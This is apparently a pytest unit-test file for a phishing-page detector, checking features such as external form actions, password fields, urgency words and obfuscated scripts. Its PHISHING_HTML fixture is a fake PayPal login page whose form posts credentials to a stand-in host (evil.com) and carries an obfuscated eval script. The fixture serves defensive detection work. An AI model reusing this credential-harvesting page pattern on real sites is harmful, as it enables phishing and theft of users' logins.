"""Unit tests for page_features and content_features modules."""

import sys
import os

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

import pytest
from features.page_features import (
    iframe_count,
    external_links_ratio,
    favicon_external,
    form_action_external,
    script_count,
    has_password_field,
    anchor_tag_ratio,
    has_login_form,
    extract_page_features,
)
from features.content_features import (
    page_title,
    title_length,
    title_brand_mismatch,
    urgency_keyword_count,
    security_keyword_count,
    brand_keyword_count,
    word_count,
    text_to_html_ratio,
    has_copyright,
    has_terms_of_service,
    hidden_element_count,
    obfuscated_script_count,
    extract_content_features,
)

LEGIT_HTML = """
<!DOCTYPE html>
<html>
<head>
  <title>Amazon - Shop Online</title>
  <link rel="icon" href="/favicon.ico">
</head>
<body>
  <p>Welcome to Amazon. <a href="/products">Products</a></p>
  <p>© 2024 Amazon Inc. All rights reserved. <a href="/privacy">Privacy Policy</a></p>
  <p><a href="mailto:support@amazon.com">Contact us</a></p>
</body>
</html>
"""

PHISHING_HTML = """
<!DOCTYPE html>
<html>
<head>
  <title>PayPal - Secure Login</title>
  <link rel="icon" href="https://evil.com/favicon.ico">
</head>
<body>
  <p>URGENT: Verify your account immediately or it will be suspended!</p>
  <p><a href="#">Home</a> <a href="#">About</a> <a href="#">Contact</a></p>
  <iframe src="https://other-domain.com/track"></iframe>
  <form action="https://evil.com/collect" method="POST">
    <input type="text" name="username" placeholder="Email">
    <input type="password" name="password" placeholder="Password">
    <button type="submit">Sign In</button>
  </form>
  <script>eval(unescape('%61%6c%65%72%74%28%31%29'))</script>
  <div style="display:none">hidden content</div>
</body>
</html>
"""

BASE_URL = "https://www.amazon.com"
PHISHING_URL = "http://paypal-login.xyz"


# ---------------------------------------------------------------------------
# Page feature tests
# ---------------------------------------------------------------------------


class TestIframeCount:
    def test_no_iframe(self):
        assert iframe_count(LEGIT_HTML) == 0

    def test_with_iframe(self):
        assert iframe_count(PHISHING_HTML) == 1


class TestExternalLinksRatio:
    def test_all_internal(self):
        ratio = external_links_ratio(LEGIT_HTML, BASE_URL)
        assert ratio == 0.0

    def test_no_base(self):
        ratio = external_links_ratio(LEGIT_HTML, "")
        assert 0.0 <= ratio <= 1.0


class TestFaviconExternal:
    def test_internal_favicon(self):
        assert favicon_external(LEGIT_HTML, BASE_URL) == 0

    def test_external_favicon(self):
        assert favicon_external(PHISHING_HTML, PHISHING_URL) == 1


class TestFormActionExternal:
    def test_no_external_form(self):
        assert form_action_external(LEGIT_HTML, BASE_URL) == 0

    def test_external_form(self):
        assert form_action_external(PHISHING_HTML, PHISHING_URL) == 1


class TestScriptCount:
    def test_legit(self):
        assert script_count(LEGIT_HTML) == 0

    def test_phishing(self):
        assert script_count(PHISHING_HTML) == 1


class TestHasPasswordField:
    def test_legit_no_password(self):
        assert has_password_field(LEGIT_HTML) == 0

    def test_phishing_has_password(self):
        assert has_password_field(PHISHING_HTML) == 1


class TestAnchorTagRatio:
    def test_legit(self):
        ratio = anchor_tag_ratio(LEGIT_HTML)
        assert 0.0 <= ratio <= 1.0

    def test_phishing_null_hrefs(self):
        ratio = anchor_tag_ratio(PHISHING_HTML)
        assert ratio > 0.0


class TestHasLoginForm:
    def test_legit_no_login(self):
        assert has_login_form(LEGIT_HTML) == 0

    def test_phishing_has_login(self):
        assert has_login_form(PHISHING_HTML) == 1


class TestExtractPageFeatures:
    def test_empty_html_returns_zeros(self):
        feat = extract_page_features("", "http://example.com")
        assert all(v == 0 or v == 0.0 for v in feat.values())

    def test_returns_dict(self):
        feat = extract_page_features(LEGIT_HTML, BASE_URL)
        assert isinstance(feat, dict)
        assert len(feat) > 0

    def test_all_numeric(self):
        feat = extract_page_features(PHISHING_HTML, PHISHING_URL)
        for key, val in feat.items():
            assert isinstance(val, (int, float)), f"{key}: {val}"


# ---------------------------------------------------------------------------
# Content feature tests
# ---------------------------------------------------------------------------


class TestPageTitle:
    def test_legit(self):
        assert "Amazon" in page_title(LEGIT_HTML)

    def test_phishing(self):
        assert "PayPal" in page_title(PHISHING_HTML)

    def test_no_title(self):
        assert page_title("<html><body>no title</body></html>") == ""


class TestTitleLength:
    def test_positive(self):
        assert title_length(LEGIT_HTML) > 0


class TestTitleBrandMismatch:
    def test_mismatch(self):
        # Title says "Amazon" but URL domain has nothing to do with amazon
        html = "<html><head><title>Amazon Secure Login</title></head></html>"
        url = "http://totally-legit-shop.xyz/login"
        assert title_brand_mismatch(html, url) == 1

    def test_no_mismatch(self):
        assert title_brand_mismatch(LEGIT_HTML, BASE_URL) == 0


class TestUrgencyKeywordCount:
    def test_phishing_urgent(self):
        assert urgency_keyword_count(PHISHING_HTML) > 0

    def test_legit_low(self):
        assert urgency_keyword_count(LEGIT_HTML) == 0


class TestSecurityKeywordCount:
    def test_phishing_security_words(self):
        assert security_keyword_count(PHISHING_HTML) > 0


class TestBrandKeywordCount:
    def test_legit_has_amazon(self):
        assert brand_keyword_count(LEGIT_HTML) >= 1


class TestWordCount:
    def test_positive(self):
        assert word_count(LEGIT_HTML) > 0


class TestTextToHtmlRatio:
    def test_range(self):
        ratio = text_to_html_ratio(LEGIT_HTML)
        assert 0.0 < ratio < 1.0

    def test_empty(self):
        assert text_to_html_ratio("") == 0.0


class TestHasCopyright:
    def test_with_copyright(self):
        assert has_copyright(LEGIT_HTML) == 1

    def test_without_copyright(self):
        assert has_copyright("<html><body>nothing</body></html>") == 0


class TestHasTermsOfService:
    def test_with_privacy_policy(self):
        assert has_terms_of_service(LEGIT_HTML) == 1

    def test_without(self):
        assert has_terms_of_service("<html><body>nothing</body></html>") == 0


class TestHiddenElementCount:
    def test_phishing_hidden(self):
        assert hidden_element_count(PHISHING_HTML) >= 1

    def test_legit_none(self):
        assert hidden_element_count(LEGIT_HTML) == 0


class TestObfuscatedScriptCount:
    def test_phishing_obfuscated(self):
        assert obfuscated_script_count(PHISHING_HTML) >= 1

    def test_legit_none(self):
        assert obfuscated_script_count(LEGIT_HTML) == 0


class TestExtractContentFeatures:
    def test_empty_returns_zeros(self):
        feat = extract_content_features("", "http://example.com")
        assert all(v == 0 or v == 0.0 for v in feat.values())

    def test_returns_dict(self):
        feat = extract_content_features(LEGIT_HTML, BASE_URL)
        assert isinstance(feat, dict)

    def test_all_numeric(self):
        feat = extract_content_features(PHISHING_HTML, PHISHING_URL)
        for key, val in feat.items():
            assert isinstance(val, (int, float)), f"{key}: {val}"
